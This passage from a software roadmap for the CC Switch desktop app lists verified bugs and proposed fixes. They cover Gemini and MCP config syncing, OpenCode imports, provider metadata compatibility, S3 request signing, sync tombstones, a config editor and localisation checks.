**Verification notes.** PR1's GeminiAdapter has no backfill override, so the trait default (adapters/mod.rs:178@pr1) returns the live snapshot unchanged. read_snapshot (adapters/gemini.rs:18@pr1) returns the whole settings.json as `config`, including mcpServers and UI/preference keys. On switch-away that snapshot is saved into the outgoing provider row (services/provider/mod.rs:2852@pr1). write_gemini_live then merges the stored config keys over the current settings.json (live.rs:1188-1202@pr1). Switching back therefore re-inserts mcpServers entries that were deleted in the app. McpService reprojection only iterates DB servers (services/mcp.rs:204-225@pr1), and the Gemini MCP sync removes only ids it knows as disabled (gemini_mcp.rs:143-185@pr1), so these orphans are never removed. The Codex adapter already strips mcp_servers for exactly this reason (adapters/codex.rs:86-135@pr1). cray and upstream use the same code path.

**Evidence**

- `src-tauri/src/adapters/gemini.rs:18` @pr1 — read_snapshot returns the whole settings.json; the adapter has no backfill override
- `src-tauri/src/adapters/mod.rs:178` @pr1 — default backfill keeps the snapshot as-is
- `src-tauri/src/services/provider/live.rs:1188` @pr1 — write_gemini_live merges stored config keys (including mcpServers) over settings.json
- `src-tauri/src/adapters/codex.rs:86` @pr1 — reference: the Codex backfill strips mcp_servers
- `src-tauri/src/adapters/gemini.rs:41` @pr1 — GeminiAdapter lacks a backfill override
- `src-tauri/src/services/provider/live.rs:1191` @pr1 — write_gemini_live inserts the stored mcpServers
- `src-tauri/src/adapters/codex.rs:104` @pr1 — reference implementation for Codex
- `src-tauri/src/services/provider/live.rs:1234` @pr1 — write_json_file on merged JSONC value
- `src-tauri/src/gemini_config.rs:564` @pr1 — selectedType write uses write_json_preserving
- `src-tauri/tests/live_file_safety.rs:183` @pr1 — test parses the output with strict serde_json, which locks in comment loss

**Proposal.** Add fn backfill(&self, provider, live) to GeminiAdapter that removes config.mcpServers, mirroring codex.rs:86-135. MCP is owned by McpService and reprojected from the DB. As a second guard, skip the mcpServers key when write_gemini_live merges stored config (live.rs:1188-1202). Add a one-off migration that strips settingsConfig.config.mcpServers from existing Gemini provider rows. Consider keeping only provider-owned keys (security.auth.selectedType, model.*) instead of the whole file. Tests: (a) live settings.json has an mcpServers entry that is not in the DB; after switching away, the outgoing row has no mcpServers; (b) after switching back, settings.json does not regain the orphan.

**Also covers**

- B7b-05: Strip mcpServers from Gemini backfill snapshots to stop MCP server resurrection
- P5-06: Preserve Gemini settings.json comments on provider switch (stop using write_json_file)

**Acceptance criteria**

- [ ] Test: switch A->B, delete an MCP server from the DB, switch B->A; the server is absent from settings.json
- [ ] Stored Gemini provider configs no longer contain mcpServers after backfill or after the migration
- [ ] A settings.json preference changed while on B survives switching back to A
- [ ] Test: backfilling a Gemini provider produces settings_config.config without mcpServers
- [ ] After the switch, settings.json still contains the original comment

Sources: B7a-02 (verified:confirmed), B7b-05 (verified:confirmed), P5-06 (finder-reported) · previous roadmap: CFG-40, CFG-42

### CCS-080 — MCP lifecycle: remove from every app before deleting the row; respect enabled:false

`fix` · **P2** · M2 · track E (Live config and local-data integrity) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **partial**. MCP delete cleans every app with aggregated errors, user entries and enabled:false kept, Codex url-only import fixed (B19). Remaining (maintainer decision): atomic MCP upsert (current) vs partial apply.

**Problem.** Suppose ~/.claude.json is temporarily unparsable (Claude Code mid-write) or contains a non-object user entry. Deleting a server removes the DB row, fails at Claude and never removes it from Codex/Gemini/OpenCode/Hermes; those live entries are orphaned and invisible in CC Switch. Enabling a server for claude+codex+gemini fails at Claude and leaves Codex and Gemini unwritten, while the DB, and the UI after reload, shows all three enabled.

**Verification notes.** On main, services/mcp.rs:28 saved the DB first, delete (61-64) removed the DB row before the live entries, sync_server_to_apps aborted at the first failing app, and claude_mcp.rs:366 failed on any non-object user entry. PR1 13a51bd (SVC-12) fixes upsert and toggle. upsert_server validates, writes live first, reverts the apps already touched on failure and saves the DB last (services/mcp.rs:23-55). toggle_app also writes live first and reverts on failure (98-121). sync_all_enabled aggregates errors, and the Claude projection touches only managed ids, so non-object user entries no longer block writes. Still present on PR1: delete_server deletes the DB row first (line 84), then remove_server_from_all_apps (147-157) returns at the first failing app (line 154 '?'). With a broken ~/.claude.json, the server stays in Codex, Gemini, OpenCode and Hermes but is gone from CC Switch, so the user can't see or remove it there.

**Evidence**

- `src-tauri/src/services/mcp.rs:84` @pr1 — DB row deleted before any live removal
- `src-tauri/src/services/mcp.rs:154` @pr1 — the first failing app aborts the rest
- `src-tauri/src/mcp/codex.rs:406` @pr1 — malformed config.toml is now an error (CFG-45), so this path is easier to hit
- `src-tauri/src/services/mcp.rs:57` @upstream — same order (:57-69, :154-164)
- `src-tauri/src/mcp/opencode.rs:76` @pr1 — local entries always get enabled:true
- `src-tauri/src/mcp/opencode.rs:96` @pr1 — remote entries always get enabled:true
- `src-tauri/src/mcp/merge.rs:47` @pr1 — merge forces enabled=true
- `src-tauri/src/mcp/opencode.rs:249` @pr1 — import ignores the live enabled flag
- `src-tauri/src/mcp/codex.rs:57` @pr1 — a missing type defaults to stdio, so url-only servers are dropped
- `src-tauri/src/mcp/codex.rs:127` @pr1 — 'return changed;' skips every remaining server

**Proposal.** Reorder delete_server. First call remove_server_from_app for every enabled app and collect the failures. Delete the DB row only when all succeed. Otherwise save the row with only the failed apps still flagged and return an aggregated AppError naming them. Test in tests/mcp_commands.rs: invalid JSON in ~/.claude.json, delete a claude+codex server; the Codex entry is removed, the row remains with claude=true, and the error names claude.

**Also covers**

- I3-07: Remove an MCP server from every app before deleting its DB row, collecting errors
- B9-10: OpenCode MCP sync re-enables servers the user disabled with enabled:false
- B9-11: Fix Codex MCP import dropping url-only servers and aborting on unknown types

**Acceptance criteria**

- [ ] With a broken ~/.claude.json, deleting a server still removes it from Codex/Gemini and returns an aggregated error; the DB row is retained or tombstoned
- [ ] Upsert writes every healthy app when one app fails
- [ ] A non-object user entry in mcpServers is preserved and does not block writes
- [ ] One app failing does not prevent cleanup of the others
- [ ] Round-trip test: an existing entry with enabled:false, timeout and oauth keeps them after syncing the same id
- [ ] Importing [mcp_servers.a] url=... yields an http server

Sources: B9-12 (verified:confirmed), I3-07 (finder-reported), B9-10 (verified:confirmed), B9-11 (verified:confirmed) · previous roadmap: CFG-16, CFG-40, CFG-42, SVC-12

### CCS-081 — OpenCode: read-only OMO import, back up hand-edited .jsonc, honour OPENCODE_CONFIG and opencode.jsonc

`fix` · **P2** · M2 · track E (Live config and local-data integrity) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **partial**. OMO startup import read-only, pins kept within a family, JSONC preserved, OMO backups, OPENCODE_CONFIG_DIR and macOS login-shell env (B20). Remaining: remember pins across Slim/standard switches; delete_config_file removes every candidate file; compile the macOS login-shell capture on a macOS runner.

**Problem.** Consider an OpenCode user with both oh-my-openagent.jsonc and oh-my-opencode-slim.jsonc, standard active. On CC Switch's first launch the SLIM import runs last, so opencode.json ends up with only the Slim plugin and the DB marks Slim current: OpenCode silently switches agent framework. A user who pinned oh-my-opencode@3.1.0 is moved to @latest. A user who removed the plugin but kept the config gets it re-enabled. Every imported .jsonc loses its comments and key order.

**Verification notes.** On main, startup (lib.rs:712-757) imported both OMO variants. import_from_local (omo.rs:295) always called write_config_to_file, which rewrote the .jsonc and called add_plugin. add_plugin (opencode_config.rs:210-245) drops every entry of both families, pinned versions included, then pushes @latest, and set_omo_provider_current deactivates the other variant. PR1 02c26ff (SVC-47) only skips the JSONC rewrite when the canonical file was imported (omo.rs:300-305). Still present on PR1: startup still imports both variants independently (lib.rs:1605-1668). import_from_local still marks the imported provider current (omo.rs:296-299). It still calls add_plugin with 'oh-my-openagent@latest' or 'oh-my-opencode-slim@latest' (omo.rs:46, 58, 304). add_plugin (opencode_config.rs:237-275) still filters out both families, pins included, before pushing @latest. Legacy-named files are still rewritten (omo.rs:307). When both files exist, Slim (imported last) wins in opencode.json and in the DB, and a pin like oh-my-opencode@3.1.0 becomes @latest.

**Evidence**

- `src-tauri/src/services/omo.rs:296` @pr1 — import marks the imported variant current
- `src-tauri/src/services/omo.rs:304` @pr1 — add_plugin(<variant>@latest) during import
- `src-tauri/src/services/omo.rs:307` @pr1 — legacy file names are rewritten
- `src-tauri/src/opencode_config.rs:237` @pr1 — add_plugin removes both families, pins included
- `src-tauri/src/services/omo.rs:206` @pr1 — delete_config_file removes every candidate with no backup
- `src-tauri/src/services/omo.rs:175` @pr1 — write_profile_config overwrites without backfill
- `src-tauri/src/services/provider/mod.rs:2788` @pr1 — switch writes one variant and silently deletes the other
- `src-tauri/src/services/provider/mod.rs:2501` @pr1 — deleting the current OMO provider deletes its files
- `src-tauri/src/opencode_config.rs:42` @pr1 — only override, XDG_CONFIG_HOME, default
- `src-tauri/src/config.rs:130` @pr1 — tool_env_dir reads process env only

**Proposal.** Give import_from_local an import-only mode used at startup. It saves the provider, never calls add_plugin or write_config_to_file, and leaves legacy files in place. Derive the current variant from opencode.json's plugin array: whichever family is present, at any version, is current; if neither, none is. In add_plugin, keep an existing same-family spec and its version pin; switch families only on an explicit user switch. Test: with both variant files and plugin ['oh-my-opencode@3.1.0'], startup leaves opencode.json and both .jsonc files byte-identical and marks standard as current.

**Also covers**

- B9-18: OMO: backfill or back up hand-edited .jsonc before rewrite/delete; delete only the file CC Switch wrote
- P5-15: Finish CFG-12: honour OPENCODE_CONFIG/OPENCODE_CONFIG_DIR and capture the login-shell env
- B7b-11: Support opencode.jsonc as OpenCode's global config file

**Acceptance criteria**

- [ ] Startup test with both variant files and plugin: ["oh-my-opencode@3.1.0"]: opencode.json and both .jsonc files are byte-identical afterwards, and the DB marks standard current
- [ ] Startup with a config file but no plugin entry adds no plugin
- [ ] Switching variants in the UI keeps a pinned version string
- [ ] Trailing-comma JSONC imports successfully
- [ ] With CODEX_HOME set only in the login shell, the Settings panel shows 'from CODEX_HOME' for a Dock-launched app
- [ ] Test: an opencode.json with // comments and a custom key order keeps both after set_provider, remove_provider and set_mcp_server

Sources: B9-17 (verified:confirmed), B9-18 (verified:confirmed), P5-15 (finder-reported), B7b-11 (verified:partially) · previous roadmap: CFG-07, CFG-09, SVC-47

### CCS-082 — Make ProviderMeta forward-compatible and validate OpenCode/OpenClaw structure at save

`fix` · **P2** · M2 · track E (Live config and local-data integrity) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B20 (2d579899b, cc9c64bb1, 84da107f0, d6da14b98).

**Problem.** A device on version N+1 writes a new meta field or a new enum variant. A device on version N downloads the dump:
- Unknown fields are dropped.
- One unknown variant resets the entire meta: usage script, common_config_enabled, cost multiplier, auth binding.

The next save on N, for example the full-row backfill on every switch-away (mod.rs:2655), persists the truncated meta. The next upload propagates the loss back to N+1. Nothing is logged.

**Verification notes.** The finding was valid on main: a meta parse failure produced ProviderMeta::default() and settings_config became Null, and these were written back. PR1's DB-24 (34fd128) made parse_provider_json strict (database/dao/providers.rs:31-47@pr1): a row that fails to parse is skipped, and save_provider refuses to overwrite it (providers.rs:269@pr1). The silent reset is gone. Two problems remain. First, ProviderMeta (src-tauri/src/provider/mod.rs:404@pr1) has no #[serde(flatten)] catch-all. Fields written by a newer client, for example through WebDAV/S3 sync (the providers table is synced), are silently dropped on read and then erased by the next full-row save: backfill (services/provider/mod.rs:2852@pr1), update, or sort. Second, strict types turn a newer value into a parse failure: the ClaudeDesktopMode enum (provider/mod.rs:339), UsageScript's required fields (225) and AuthBindingSource (314). Under DB-24 that failure now hides the whole provider on the older client. cray and upstream still have main's lenient default-on-error behaviour.

**Evidence**

- `src-tauri/src/provider/mod.rs:404` @pr1 — ProviderMeta has no #[serde(flatten)] extra map
- `src-tauri/src/provider/mod.rs:339` @pr1 — strict ClaudeDesktopMode enum
- `src-tauri/src/provider/mod.rs:225` @pr1 — UsageScript with required fields
- `src-tauri/src/database/dao/providers.rs:31` @pr1 — parse_provider_json is strict; the row is skipped on meta parse failure
- `src-tauri/src/services/provider/mod.rs:3707` @pr1 — OpenCode/OpenClaw/Hermes: object-only checks (3707-3740)
- `src-tauri/src/adapters/opencode.rs:87` @pr1 — live write requires npm or options
- `src-tauri/src/adapters/openclaw.rs:71` @pr1 — live write requires baseUrl, api or models
- `src-tauri/src/services/provider/mod.rs:2215` @pr1 — add() saves the row before the live write at 2230
- `src-tauri/src/services/provider/mod.rs:2400` @pr1 — update(): save_provider first
- `src-tauri/src/services/provider/mod.rs:2459` @pr1 — live write afterwards (non-takeover path)

**Proposal.** Add #[serde(flatten, default)] pub extra: serde_json::Map<String, Value> to ProviderMeta, and to nested structs likely to grow. Keep it out of the specta bindings or type it as Record<string, unknown>, and make sure save_provider serializes it back. Give strict enums a fallback: #[serde(other)] Unknown, or a custom deserializer that maps unknown strings to None and keeps the raw value in extra. Add #[serde(default)] to the required fields of UsageScript and AuthBindingSource, so a newer value degrades instead of making parse_provider_json skip the row. Test: a meta JSON with {"futureField":1,"claudeDesktopMode":"future"} round-trips through get_all_providers and save_provider; the provider still appears in the list and futureField survives.

**Also covers**

- B7a-21: Validate OpenCode/OpenClaw provider structure at save time; add() persists invalid rows before the live write fails
- I3-08: Write live config before saving the DB when editing the current provider

**Acceptance criteria**

- [ ] A meta JSON with an unknown key and an unknown claudeDesktopMode value round-trips through get_all_providers -> save_provider byte-for-byte (test)
- [ ] Backfill leaves the meta column unchanged (test)
- [ ] Parse failures log a warning naming the provider
- [ ] add() with an OpenCode payload lacking npm and options fails validation and creates no DB row
- [ ] Live write failure leaves the DB unchanged

Sources: B7a-06 (verified:confirmed), B7a-21 (verified:confirmed), I3-08 (finder-reported) · previous roadmap: CFG-24, DB-24

### CCS-083 — Fix S3 key encoding and China/FIPS/dualstack endpoints

`fix` · **P2** · M2 · track F (Sync, backup and usage data) · severity medium · effort S · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B21 (35967b451).

**Problem.** A profile such as 'work+home' or 'mac(office)' makes every S3 request fail with 403 SignatureDoesNotMatch. s3_status_error reports that as 'verify your Access Key ID and Secret', so users chase the wrong problem. A '#' in the profile truncates all three keys to the same object. The upload then 'succeeds', but manifest.json overwrites db.sql and every later download fails verification. The same profile works on WebDAV, because path_segments_mut encodes it correctly.

**Verification notes.** Still present on PR #1. s3_key (src-tauri/src/services/s3_sync.rs:220@pr1) joins remote_root and profile verbatim, and build_object_url (services/s3.rs:64) format!s the key into the URL. The url crate leaves !$&'()*+,;=:@[] unencoded in paths, but SigV4 requires every byte outside the unreserved set to be percent-encoded in the canonical URI. The signer uses url.path() as canonical_uri (s3.rs:155); uri_encode (s3.rs:106) exists but is only applied to query parameters. A remote_root or profile containing, say, an apostrophe or parentheses therefore yields SignatureDoesNotMatch (403), and s3_status_error (s3.rs:294) misreports that as wrong credentials. '#' and '?' cut the key off into a fragment or query. validate_remote_layout (sync_protocol.rs:413) only rejects '.'/'..' segments, control characters, backslash, and '/' in the profile; S3SyncSettings::validate (settings.rs:244) adds no path checks. SVC-15 (a2c2877) is marked done but only covered header panics and dot segments. WebDAV encodes correctly through path_segments_mut (webdav.rs:65).

**Evidence**

- `src-tauri/src/services/s3.rs:155` @pr1 — canonical_uri taken from url.path() without SigV4 encoding
- `src-tauri/src/services/s3.rs:64` @pr1 — key format!-ed into the URL
- `src-tauri/src/services/s3_sync.rs:220` @pr1 — s3_key built from raw settings
- `src-tauri/src/services/sync_protocol.rs:413` @pr1 — validate_remote_layout lacks #, ?, % checks
- `src-tauri/src/services/s3.rs:35` @pr1 — substring AWS detection
- `src-tauri/src/services/s3.rs:78` @pr1 — same in bucket URL
- `src-tauri/src/services/s3.rs:746` @pr1 — tests lack China/FIPS/dualstack
- `src-tauri/src/services/s3.rs:294` @pr1 — error body ignored; 401/403 always blamed on keys
- `src-tauri/src/services/s3.rs:346` @pr1 — test_connection is HEAD bucket only
- `src-tauri/src/services/webdav.rs:384` @pr1 — WebDAV error body ignored

**Proposal.** 1. In build_object_url, encode each key segment with uri_encode(segment, false) (RFC 3986 unreserved set only) and join with '/', so the request path is already SigV4-encoded. 2. In the signer, use that same encoded path as canonical_uri and do not encode it a second time (S3 uses single encoding). Keep url.path() only if it is guaranteed to equal the pre-encoded path, and add a debug_assert for that. 3. In validate_remote_layout (or S3SyncSettings::validate), reject '#', '?' and '%' in remote_root and profile, or restrict segments to a safe character class. 4. Tests: the canonical request for key "my root/it's (1)/db.sql" matches an AWS SigV4 reference vector; build_object_url output contains %27, %28 and %29; validation rejects '#' and '?'. See also B10-22 for the misleading 403 hint.

**Also covers**

- B10-17: Stop rewriting AWS China/FIPS/dualstack S3 endpoints to the global amazonaws.com host
- B10-22: Surface S3/WebDAV error codes from response bodies and test write access

**Acceptance criteria**

- [ ] Signing keys containing each of ' ( ) ! * @ : + , ; = $ & yields AWS-reference canonical requests (unit tests)
- [ ] save_settings rejects or normalises profile/remote_root containing '#', '?', '..' or control characters
- [ ] Ignored live test against MinIO/R2 round-trips with profile 'a+b (c)'
- [ ] Unit tests: s3.cn-north-1.amazonaws.com.cn, s3-fips.us-east-1.amazonaws.com and a VPC endpoint produce URLs on those hosts
- [ ] Unit tests map SignatureDoesNotMatch, RequestTimeTooSkewed and AuthorizationHeaderMalformed bodies to distinct localized messages

Sources: B10-08 (verified:confirmed), B10-17 (verified:confirmed), B10-22 (verified:confirmed) · previous roadmap: SVC-15

### CCS-084 — Finish DB-20 tombstones or remove them; derive auto-sync triggers from SYNC_SYNCED_TABLES

`fix` · **P2** · M2 · track F (Sync, backup and usage data) · severity low · effort XL · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **partial**. Tombstones of live rows purged on import/restore, migration v30 resets upgraded row stamps, one table drives auto-sync (B07, B09). Remaining: maintainer approval of the row-merge design (HLC, tie-break, tombstone export, retention) before merge code.

**Problem.** Today deletions propagate only by whole-snapshot replacement. A force-upload from a device that missed a deletion resurrects the row everywhere. Restoring yesterday's backup to undo a provider delete leaves a tombstone beside the restored provider. Once a row merge starts using tombstones, that provider (or one re-added by a forced download) would be deleted again. Because v22 stamped the upgrade time, the device upgraded last would win every last-writer-wins comparison. Concurrent edits tie on rev, and clock skew decides the rest.

**Verification notes.** The v22 upgrade stamps existing rows with sync_rev=1 and sync_updated_at=now (src-tauri/src/database/sync_rows.rs:67-75@pr1). The update trigger bumps OLD.sync_rev+1 per device (sync_rows.rs:122-126@pr1). sync_tombstones_since is #[allow(dead_code)] and has no callers (sync_rows.rs:173-174@pr1), and sync_diff ignores sync_rev/sync_updated_at (database/sync_diff.rs:24@pr1). Tombstones are skipped from the sync export and the dump (backup.rs:52, 1346-1348@pr1) and preserved on sync import and restore (backup.rs:64, 70@pr1), while Backup::step replacement fires no AFTER INSERT trigger, so a restored row keeps its tombstone. The roadmap marks DB-20 PARTIAL. All of this is latent: nothing reads the data yet, so there is no user-visible effect today.

**Evidence**

- `src-tauri/src/database/sync_rows.rs:67` @pr1 — upgrade stamps every existing row with sync_updated_at = now
- `src-tauri/src/database/sync_rows.rs:39` @pr1 — wall-clock julianday milliseconds
- `src-tauri/src/database/sync_rows.rs:125` @pr1 — each device bumps rev from its own counter, so concurrent edits tie
- `src-tauri/src/database/sync_rows.rs:174` @pr1 — sync_tombstones_since is dead code
- `src-tauri/src/services/auto_sync.rs:117` @pr1 — hardcoded list without profiles and model_pricing
- `src-tauri/src/database/backup.rs:30` @pr1 — SYNC_SYNCED_TABLES includes model_pricing and profiles
- `src-tauri/src/database/mod.rs:221` @pr1 — the update hook routes every main-schema write through the filter
- `src-tauri/src/services/auto_sync.rs:118` @pr1 — hardcoded trigger list lacks model_pricing/profiles
- `src-tauri/src/database/backup.rs:346` @pr1 — export does not normalize PROXY_CONFIG_DEVICE_COLUMNS
- `src-tauri/src/database/backup.rs:40` @pr1 — profiles is in SYNC_SYNCED_TABLES

**Proposal.** Short term: after import_sql_string_inner and restore_from_backup, run `DELETE FROM sync_tombstones WHERE (table_name,row_key) IN (<keys present in the versioned tables>)`. Stamp upgraded rows with sync_updated_at=0, and make the module doc say tombstones are not consumed yet. Before any row merge, add an HLC plus a device-id tie-break.

**Also covers**

- P4-12: Derive auto-sync trigger tables from SYNC_SYNCED_TABLES so profile and pricing edits upload
- B10-21: Derive auto-sync triggers from SYNC_SYNCED_TABLES and keep device-only proxy_config columns out of the sync export
- B6-07: Trigger WebDAV/S3 auto-upload on profile changes

**Acceptance criteria**

- [ ] After sync import or restore, no tombstone shares (table, key) with a live row (test)
- [ ] Upgraded rows carry sync_updated_at = 0; only real edits set a time
- [ ] A merge design (HLC, tie-break, tombstone export, retention vs. offline devices) is approved before any code
- [ ] A test asserts that every SYNC_SYNCED_TABLES entry triggers and no SYNC_SKIP_TABLES entry does
- [ ] Creating a profile or editing model pricing triggers an auto-sync upload
- [ ] A single shared table drives export skip, import preserve and the auto-sync triggers for both backends.

Sources: P4-10 (spot-checked:confirmed), P4-12 (finder-reported), B10-21 (verified:confirmed), B6-07 (verified:confirmed) · previous roadmap: DB-06, DB-28

### CCS-085 — Make the Claude common-config editor a draft; fix EndpointSpeedTest and preset reset bugs

`fix` · **P2** · M2 · track G (Frontend correctness, a11y and i18n) · severity high · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B23 (0ec64e5fb, e5c51a341, 221755f8a).

**Problem.** Cancel cannot undo anything. Each keystroke has already changed the global Claude snippet, the active provider's live settings file and possibly the commonConfigEnabled flag of legacy providers. A user who experiments and then cancels ends up with different effective settings for every Claude provider that uses common config.

**Verification notes.** Main: Cancel and Save both call onModalClose (CommonConfigEditor.tsx:292-298@main). The editor's onChange is handleCommonConfigSnippetChange, which calls configApi.setCommonConfigSnippet('claude', value) for every valid value and '' for an empty editor (useCommonConfigSnippet.ts:231-275@main). The backend then migrates with the previous snippet, stores the new one and re-syncs live (config.rs:306-353@main). PR #1 keeps this on purpose: commit 2885339a4 introduced one CommonConfigModal with 'a draft mode (Codex/Gemini: onSave) and a live mode (Claude: onChange)'. CommonConfigEditor.tsx:257@pr1 passes onChange, so the modal runs in live mode, where Cancel and Save only close (CommonConfigModal.tsx:35-39 and 82-93@pr1). useCommonConfigSnippet.ts:205-286@pr1 still persists on every change (213, 244). JsonEditor fires onChange per keystroke with no debounce (JsonEditor.tsx:158-163@pr1), and configApi.setCommonConfigSnippet is a direct IPC call (lib/api/config.ts:45-50@pr1). On the backend, apply_common_config_snippet runs migrate_legacy_common_config_usage with the old snippet on every call (config.rs:360-373@pr1) and then sync_current_provider_for_app (397-405@pr1). An intermediate '{}' is a JSON object that json_is_subset matches against any settings object (live.rs:183 and 485-487@pr1), so the next save flags every Claude provider without an explicit commonConfigEnabled (services/provider/mod.rs:3008-3057@pr1). No test covers Claude cancel semantics: CommonConfigModal.test.tsx:95@pr1 tests live mode as intended behaviour.

**Evidence**

- `src/components/providers/forms/CommonConfigEditor.tsx:257` @pr1 — passes onChange, so CommonConfigModal runs in live mode for Claude
- `src/components/providers/forms/CommonConfigModal.tsx:82` @pr1 — live mode: Cancel and Save only close, nothing to revert
- `src/components/providers/forms/hooks/useCommonConfigSnippet.ts:205` @pr1 — handleCommonConfigSnippetChange persists on every valid edit (213, 244)
- `src/components/providers/forms/hooks/useCommonConfigSnippet.ts:330` @pr1 — Extract also persists immediately
- `src/components/providers/forms/EndpointSpeedTest.tsx:207` @pr1 — load effect re-runs when initialEndpoints changes
- `src/components/providers/forms/EndpointSpeedTest.tsx:137` @pr1 — re-reads stored/pending endpoints and re-adds removed ones
- `src/components/providers/forms/EndpointSpeedTest.tsx:313` @pr1 — onChange(fallback) called inside the setEntries updater
- `src/components/providers/forms/EndpointSpeedTest.tsx:395` @pr1 — handleSelect -> onChange -> parent base URL change
- `src/components/providers/forms/adapters/claude.tsx:254` @pr1 — Custom (entry null) returns without resetting apiFormat/apiKeyField/isFullUrl
- `src/components/providers/forms/adapters/claude.tsx:240` @pr1 — leaked state serialised into meta

**Proposal.** 1) In CommonConfigEditor.tsx:250-270@pr1, pass onSave (draft mode) instead of onChange. Draft mode only calls the stable setDraftValue, which is safe with JsonEditor's create-time onChange capture (JsonEditor.tsx:158-163; deps at 224 omit onChange). 2) In useCommonConfigSnippet.ts, replace handleCommonConfigSnippetChange (205-286) with saveCommonConfigSnippet(value): Promise<boolean>, modelled on the Codex save in useCodexCommonConfig.ts (~340-380). It should: validate with validateJsonConfig; treat '' as an explicit clear; call configApi.setCommonConfigSnippet('claude', value) once; on success, swap the old snippet for the new one in the form config when useCommonConfig is set; on failure, set commonConfigError and return false so the modal stays open. 3) Make Extract fill the draft instead of persisting (302-339). 4) Backend hardening (optional): in apply_common_config_snippet (config.rs:360-373), skip the legacy migration when the previous snippet parses to an empty object or table, or rely on the startup migration (lib.rs:2134). 5) Tests: typing in the Claude modal makes no setCommonConfigSnippet call; Cancel and Esc keep the stored snippet and the form's useCommonConfig; Save calls the API once. Add a Rust test: set_common_config_snippet with a previous '{}' does not flag providers.

**Also covers**

- F1-08: Stop EndpointSpeedTest reload from resurrecting removed custom endpoints in edit mode
- F1-09: Reset Claude apiFormat/apiKeyField/isFullUrl when choosing Custom; reset Codex isFullUrl on every preset change
- F1-17: Let the first-run common-config notice close when saving fails; persist only commonConfigConfirmed via settingsApi.patch

**Acceptance criteria**

- [ ] Typing in the Claude common-config modal makes no set_common_config_snippet IPC call until Save (MSW-counted test)
- [ ] Cancel/Esc restores the previous snippet and the form's useCommonConfig state
- [ ] Clearing the editor and then cancelling leaves the stored snippet unchanged
- [ ] Claude, Codex and Gemini use the same modal component and semantics
- [ ] Edit mode: removing the selected saved endpoint keeps it removed, selects a fallback, and Save calls removeCustomEndpoint for it
- [ ] Gemini Native, then Custom, saves meta.apiFormat absent or 'anthropic' and the default apiKeyField
- [ ] When the settings save rejects, Cancel or Confirm still closes the dialog and an error toast is shown

Sources: F1-04 (verified:confirmed), F1-08 (verified:confirmed), F1-09 (verified:confirmed), F1-17 (verified:confirmed) · previous roadmap: FE-PROV-10, FE-PROV-18, FE-PROV-27, FE-PROV-45

### CCS-086 — Add i18n parity CI (keys, placeholders, plurals) and prune orphan locale keys

`improve` · **P2** · M2 · track G (Frontend correctness, a11y and i18n) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **partial** · cray partial · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B24 (4719777ca).

**Problem.** Any feature PR can silently drop keys from one to three locales, and only users notice. Today zh-TW is missing 30 keys and has 2 orphans. English users see Chinese text in places such as the toast after stopping the proxy ('代理服务已停止'), the 'unpriced' cell in request logs, and the failover tooltip.

**Verification notes.** On main, CI's frontend job runs typecheck, format:check and test:unit only (.github/workflows/ci.yml:47-54@main). zh-TW is missing 30 en keys and has 2 orphans (flattened src/i18n/locales/*.json@main). proxy.server.stopped and usage.unpriced are absent from en.json, while useProxyStatus.ts:72@main uses defaultValue '代理服务已停止'. PR #1 added tests/i18n/localeParity.test.ts (keys and placeholders), tests/i18n/keyUsage.test.ts (literal keys exist in en.json) and a `pnpm i18n:check` CI step (ci.yml:97-98@pr1), and its locales are now at parity. However, there is no CJK defaultValue check: about 190 `defaultValue: "<CJK>"` remain in src@pr1. Cray has localeParity/usedKeysExist tests; upstream has none.

**Evidence**

- `tests/i18n/keyUsage.test.ts:24` @pr1 — extend with a CJK-default check
- `scripts/check-i18n.mjs:1` @pr1
- `src/i18n/locales/en.json:963` @main — sessionManager.daysAgo '{{count}} days ago'
- `src/i18n/locales/en.json:1521` @main — usage.daysAgo '{{count}} day ago'
- `src/components/sessions/utils.ts:108` @main — days < 7 branch, so count can be 1
- `src/components/UsageFooter.tsx:448` @main — usage.daysAgo with count >= 1; also CopilotQuotaFooter.tsx:32 and SubscriptionQuotaFooter.tsx:93
- `src/i18n/locales/en.json:2937` @main — openclawConfig.modelCatalog group: 12 keys with no reference
- `src/i18n/locales/en.json:2612` @main — proxy.autoFailover: 9 *Label/*Explain keys unreferenced while siblings are used
- `src/components/proxy/AutoFailoverConfigPanel.tsx:108` @main — uses only proxy.autoFailover.maxRetries and similar
- `src/config/universalProviderPresets.ts:78` @main — name '自定义网关' (custom gateway)

**Proposal.** On PR #1, only items (d) and (e) remain. Add a test that scans t(…) calls for CJK characters in defaultValue or a positional default, landed with an allowlist that is burned down over time, plus an orphan-key report.

**Also covers**

- F5-09: Fix English plurals for {{count}} strings with i18next _one/_other keys
- F5-11: Prune ~430 unreferenced locale keys (about 17% of en.json) behind an orphan check
- F5-08: Localize hardcoded Chinese preset names and descriptions shown to en/ja users
- F5-13: Default unknown system languages to English and scan all navigator.languages

**Acceptance criteria**

- [ ] On current main the test fails and lists the 30 zh-TW gaps, the zh-TW orphans and the missing en keys
- [ ] After the fixes it passes, and adding a key only to zh.json makes CI fail
- [ ] A new t(key, {defaultValue: '<CJK>'}) call makes the test fail
- [ ] t('usage.daysAgo',{count:1}) returns '1 day ago' and {count:3} returns '3 days ago'; same for sessionManager.daysAgo
- [ ] The orphan report is empty apart from the allowlist
- [ ] Test: every preset or universal preset whose name or description contains CJK has nameKey/descriptionKey defined in all 4 locales
- [ ] Unit tests for getInitialLanguage: ['de-DE'] gives 'en', ['de-DE','ja-JP'] gives 'ja', ['zh-HK'] gives 'zh-TW', and a stored preference still wins

Sources: F5-10 (spot-checked:confirmed), F5-09 (finder-reported), F5-11 (finder-reported), F5-08 (finder-reported), F5-13 (finder-reported)

### CCS-087 — Fix broken provider presets and add table-driven preset invariant tests

